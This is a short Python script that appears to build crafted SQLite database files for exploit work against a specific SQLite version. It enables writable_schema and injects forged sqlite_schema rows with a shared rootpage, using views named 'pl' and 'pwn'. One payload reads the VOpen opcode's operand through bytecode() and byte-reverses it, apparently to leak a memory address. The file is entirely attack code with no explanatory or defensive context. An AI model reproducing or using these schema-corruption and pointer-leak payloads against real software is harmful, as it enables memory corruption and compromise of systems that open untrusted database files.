import sys, os, sqlite3
sys.path.insert(0,'/tmp/xzone-write')
import gen_two as GT
CLI="/tmp/xzone-write/sqlite3_354"
def build(DB, rows):
    if os.path.exists(DB): os.remove(DB)
    GT.make_table(DB, "ft", 3, CLI)
    con = sqlite3.connect(DB)
    con.execute("CREATE VIEW pl AS SELECT NULL AS x WHERE 0")
    con.execute("CREATE VIEW pwn AS SELECT 1 AS z")
    con.execute("PRAGMA writable_schema=ON")
    mx = con.execute("SELECT max(rowid) FROM sqlite_schema").fetchone()[0]
    for i,(nm,sql) in enumerate(rows):
        con.execute("INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?,?)",
                    (mx+1+i,"table",nm,nm,2,sql))
    con.commit(); con.close()
A="CREATE TABLE IF NOT EXISTS pl(x)"
C="CREATE TABLE IF NOT EXISTS pwn AS SELECT * FROM pl"
B1="INSERT INTO pl VALUES(7)"
B2=("INSERT INTO pl SELECT unhex(substr(h,15,2)||substr(h,13,2)||substr(h,11,2)||substr(h,9,2)||"
    "substr(h,7,2)||substr(h,5,2)||substr(h,3,2)||substr(h,1,2)) FROM ("
    "SELECT substr('0000000000000000'||substr(p4,6),-16) AS h FROM ("
    "SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'))")
build("/tmp/xzone-write/e1.db",[("pl",A),("body",B1),("pwn",C)])
build("/tmp/xzone-write/e2.db",[("pl",A),("body",B2),("pwn",C)])
